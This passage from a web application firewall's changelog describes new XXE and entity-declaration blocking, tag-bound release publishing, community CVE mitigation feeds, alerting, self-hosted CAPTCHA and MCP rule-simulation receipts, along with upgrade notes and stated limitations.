- **XML documents can no longer declare entities, load an external DTD or use XInclude.** CRS reads XML element and attribute values but has no rule for what a document declares in its prolog, so XML external entity (XXE) attacks, entity-expansion bombs and out-of-band DTD fetches reached the application's parser. Managed signatures now tokenize XML request bodies (XML media types, and bodies of any type that start with markup and declare something, including UTF-16 documents) and XML-looking form fields and JSON values. They never expand or fetch anything. An `<!ENTITY …>` declaration, a `<!DOCTYPE … SYSTEM …>` or an XInclude element is refused in Block mode. The access log carries the `xml_entity_declaration`, `xml_external_dtd` or `xml_xinclude` signal and an `xml` record naming the field and kind (never the declaration text). A DOCTYPE with a PUBLIC identifier and no internal subset, as Apple property lists and legacy XHTML use, is allowed and logged as `xml_public_dtd`. Hitting a size or count bound fails closed as inspection `xml_limit`.
- **Upgrade note.** This is on by default for every policy with managed signatures, including existing ones. An application that legitimately receives XML with inline entity declarations or SYSTEM DTDs can restore the previous behavior for its policy by setting `managed_signatures.xml_inspection` to `off`.

#### Named releases publish only from one resolved tag commit (#92)


- **A release starts from a pushed version tag and nowhere else.** The release workflow's manual-dispatch path is removed: a dispatch signed under a branch identity could publish artefacts from a different revision than the tag it advertised. Pushing `v<major>.<minor>.<patch>` or a release candidate `v<major>.<minor>.<patch>-rc<N>` is the only trigger, and the new resolve job refuses any ref that is not a version tag naming the checked-out commit.
- **One commit feeds every artefact.** `scripts/release-manifest.py resolve` resolves the tag once — peeling annotated tags — and decides once whether the tag is a candidate, writing `prerelease=true|false` as the only source every later job and step reads. The image build, the packaged community rules, the signed descriptor and the `release/vX.Y.Z` descriptor branch all use that resolved commit. `image.yml` takes `release_sha` and `release_prerelease` alongside `release_tag` and refuses a release tag that arrives without its commit or its release kind; the release job re-checks out that commit, verifies the digest shape, and re-reads the remote tag immediately before creating the GitHub release, so a tag moved mid-run refuses publication instead of attaching the release page to a different commit.
- **Release candidates are pre-releases with no side effects on the feed or `latest`.** A `-rc<N>` tag (N a whole number from 1 without leading zeros; `-rc`, `-rc0`, `-rc01`, `-RC1`, `-rc.1`, `-rc1.2`, `-beta1`, `-rc1+build`, `+build` and a trailing newline are refused) is published as a GitHub pre-release with `--latest=false`, gets no `release/` branch, does not assemble the changelog (the fragments stay for the final release) and does not move the image tag `latest`; its notes say it is for testing, not for production. No release run, candidate or final, moves `latest`: only builds of main do. Everything else a final release runs, a candidate runs too.
- **Signatures are verified under the tag-bound workflow identity.** All cosign checks in the release workflow pin the certificate identity to `release.yml@refs/tags/` with the GitHub Actions OIDC issuer, matching the identity the feed client requires.
- **Each release records `release-evidence.json`.** The asset lists the tag, whether the release is a candidate, the expected source commit, the image digest and the SHA-256 and size of every published artefact; the same record appears in the run summary and is attached to the release alongside the other assets.
- **`tests/release-integrity.py` guards the bindings without a live tag, registry push or release publication.** It exercises the resolver on disposable repositories (lightweight, annotated and candidate tags, wrong commit, branch named like a tag, missing, malformed and trailing-newline tags, fetched tags including one moved on the remote), runs the publishing steps' shell with stand-ins for `gh` and `docker` for one candidate and one final tag, and asserts the workflow bindings and conditions. It runs in `make test`, in the security-check workflow, and inside the release resolve job before anything publishes. Operator guidance is in `docs/image-builds.md`.
## 2026-10-30 — .NET Brotli CVE-2026-111497 feed update

- Extend `node-brotli-request-guard` to revision 2 with explicit .NET/ASP.NET Core applicability, Microsoft advisory references and sixteen matcher regression fixtures. Preserve its ID and existing request-encoding matcher; it already covered the same inbound pattern for either runtime.
- Publish the regenerated community feed package. Existing installations sync independently of the image and explicitly refresh pinned policy copies to adopt the revision. Blocking also rejects legitimate Brotli uploads; outbound downloads and unlabelled files remain outside this partial mitigation. [Coverage and activation](docs/research/cve-2026-111497.md).

## 2026-10-26 — Policy sensitivity and curated managed sets

- Add a 1–5 sensitivity macro with synchronized advanced values, explicit Custom state and false-positive guidance. Standard/Elevated preserve outbound threshold 4. New dashboard policies choose an installed original set in Observe.
- Create immutable, one-source detection selections with source provenance and existing Coraza removal directives. Retain scoring/enforcement support, preserve policy pins, and review changed upstream files before creating replacement artifacts.
- Schema 21 stores curation metadata. Existing administrator/CSRF, MCP scope/simulation and compiled-configuration budgets remain enforced.

## 2026-10-26 — Independent rule publication

- Rule-only main pushes run community validation without rebuilding the application image. Application/build inputs, nightly schedules and manual runs retain image publication.
- Feed updates reach existing replicas through sync; policy adoption remains explicit. Image builds retain a bundled catalogue snapshot for offline bootstrap.

## 2026-10-26 — Packaged community distribution

- Replace the growing official index with a compact schema 3 release descriptor and one checksummed ZIP of separate rule files. Authors still edit one JSON per rule; tooling generates delivery artifacts. Unchanged ETags avoid the package download.
- Bound archive size, member count and expansion; reject unsafe paths, duplicate IDs, links, corrupt members and non-rule files. Preserve the complete last-good catalogue on failure.
- Upgrade only the exact official subscription URL, preserving IDs, names and pinned policy selections. Keep custom legacy formats supported; freeze the old official v2 manifest.
- Record the owner-merged 100-CVE research expansion: 93 partial guards plus the original two, including 53 endpoint-containment options with explicit compatibility costs. Fresh baselines include all bundled rules; existing selections stay pinned.

## 2026-10-26 — Community capacity safety

- Count enabled community rules consistently with snapshot compilation when checking assignment capacity; oversized writes roll back. Baseline upgrades preserve working protection when policy/global capacity would be exceeded.
- Corpus tests support JSON-body simulations and future catalogue sizes. No additional CVE rules are published by this fix.

## 2026-10-26 — Single shipped rule feed

- Remove the separate starter-feed shortcut and retire its official subscription once on upgrade. Imported native rules, active state and custom sources remain intact. Community mitigations are the single shipped feed; the historical starter JSON stays available for compatibility.

## 2026-10-26 — Policy-owned community controls and contributions

- Policies now own the community enable switch, all/individual selection, coverage review and targeted refresh; feed pages manage subscription/sync and read-only review. Disabling preserves selections and legacy scoped rules keep their scope.
- Baseline protection enables all shipped community mitigations using bundled, reviewed initial rules. A one-time upgrade adds the absent selection without replacing other settings; subsequent choices persist. These guards can block legitimate multipart/Brotli uploads.
- Public fork/PR contribution instructions, rule request/correction forms, a submission template, CODEOWNERS and revision/regression CI checks. Image publishing depends on community validation. Required-review branch settings are checked in; a GitHub administrator must activate them to enforce review.

## 2026-10-26 — Shared mitigation catalogue

- Workspace feeds use a checksummed manifest and one independently versioned JSON file per rule, with CVEs, applicability, compatibility risks and bounded regression cases. Sync every 12 hours or manually; failed updates preserve the last good catalogue.
- Review/search individual rules or packs and apply them to selected policies. Published copies retain provenance and stay pinned until an explicit refresh. Catalogue updates invalidate stale MCP simulations without changing enforcement.
- One-time community subscription includes opt-in Node.js Brotli and PHP multipart delivery-path guards. These are partial mitigations, with documented upload compatibility costs; patch affected runtimes.
- Schema 20 preserves legacy application feeds/imports and existing policy assignments. Removing the default subscription persists across restarts.
- Reviewed documentation now separates completed controls from remaining limitations, including automatic access/audit retention, administrator MFA, resource-scoped authority and online key rotation.

## 2026-10-26 — Alerts and dashboard improvements

### Added

- Configurable alert inbox, scoped trigger rules and asynchronous notification delivery: signed automation/generic webhooks, Slack, Discord, Gotify, ntfy and an optional existing Apprise bridge. PostgreSQL coordinates replicas, encrypted destination settings, cooldowns, retry leases and acknowledgement. MCP exposes investigation/acknowledgement; a configured external receiver wakes the operator’s agent. [Alert setup and guarantees](docs/alerts.md).

### Improved

- Local live traffic flow now uses compact proxy-host pills, stable alphabetical order, name/domain search and paging (12 hosts on wide screens, 6 on narrow screens). Selected-host filtering preserves navigation to other hosts and labels their counts outside the filter; bounded pulses, direct links, disabled states and reduced motion remain supported. [Local map](docs/dashboard.md#local-traffic-flow).

### Operational boundaries

- Additive schema version 19; no destinations or rules are created automatically. Notifications do not change WAF configuration versions. History retains 30 days and approximately 1000 alerts; at-least-once delivery requires receiver deduplication. The current MCP transport remains stateless: users configure their own webhook receiver or polling agent.

## 2026-10-25 — Bot verification and platform hardening

### Added

- Explicit Website/API/SSE proxy-host profiles. API/SSE use JSON gateway denials, omit browser-header mismatch scoring, and block suspicious clients without browser CAPTCHA. All retain policy-configured signatures/body limits. Existing Web defaults are preserved; existing streaming hosts now use machine-client bot handling. [Profiles](docs/body-inspection.md#endpoint-profiles).

- Selective, fully self-hosted image/audio CAPTCHA with explainable suspicion scores, expiring application/client-bound clearance and PostgreSQL-backed multi-replica verification. Existing policies keep it disabled until configured. [Bot protection](docs/bot-protection.md).
- Enforced MCP `simulate_rule_impact` before live rule/policy/host/protection/existing-address mutations. Receipts bind the key, exact candidate and configuration version, expire after two minutes and can be used once. Unknown evidence stays unknown; unconfigured test hosts cannot satisfy assertions. [Agent workflow](docs/agent-access.md#required-simulation-before-live-protection-changes).
- Per-host Web or SSE/streaming profiles and bounded overlapping response inspection. Streams deliver immediately; detections can terminate future output, not retract sent bytes. [Inspection modes](docs/body-inspection.md).
- Optional Redis/Dragonfly rate-state backend for shared flood and bot-frequency budgets, configured in **System** with encrypted write-only credentials and connection testing. Default local mode and the two-container deployment remain available. [Shared counters](docs/shared-rate-state.md).
- Authenticated management Prometheus request/decision counters, inspection histograms, MCP completion counts and process metrics, plus secret-free structured MCP completion events. Read keys can scrape metrics with MCP disabled. [Observability](docs/observability.md).

### Verified and corrected

- Atomic configuration reload preserves admitted HTTP/1.1, HTTP/2 and upgraded connections while new requests and TLS handshakes use the refreshed policy/certificate. Invalid candidates retain the working snapshot. [Architecture](docs/architecture.md#atomic-reload-and-active-connections).
- Native client-IP rules use the resolved trusted-proxy identity. Local idle-bucket cleanup preserves full-refill semantics for large bursts. MCP tool panics and typed-nil SDK results are contained safely.
- Updated `golang.org/x/net` to v0.60.0 for available HTTP/2 advisory fixes. Dependency notices and vulnerability checks cover the distributed build. [Verification](docs/verification.md).
- Real PostgreSQL/Redis/Dragonfly, race/vet, browser/Pebble, container outage/recovery and latency checks passed. The measured small-request CRS baseline was approximately 10,808 requests/sec, 1.471 ms mean and 3.793 ms p99; these are fixture results, not production capacity. [Measurements](docs/benchmarks.md#platform-hardening-verification-2026-10-25).

### Upgrade notes and limits

- Additive schema migrations reach version 18. Existing applications default to Web, an 8192-byte streaming window and local counters; existing policies, assignments, certificates and credentials are preserved. Update all replicas before enabling new shared policy fields.
- Existing MCP enforcement clients must obtain and pass simulation receipts. Import the updated agent skill; a receipt grants no extra authority and does not impose a separate human-review requirement.
- Redis/Dragonfly is optional. Shared enforcing counters fail with 503 on backend failure; there is no automatic fallback to multiplying local budgets.
- Response inspection remains off by default. CAPTCHA does not prove bot identity, and clearance does not bypass other protections. Logging remains best effort; automatic access/audit retention, MFA and online encryption-key rotation are not implemented.

See [upgrade instructions](docs/updating.md), [current limits](docs/limitations.md) and the [limitations review](docs/limitations-review.md).
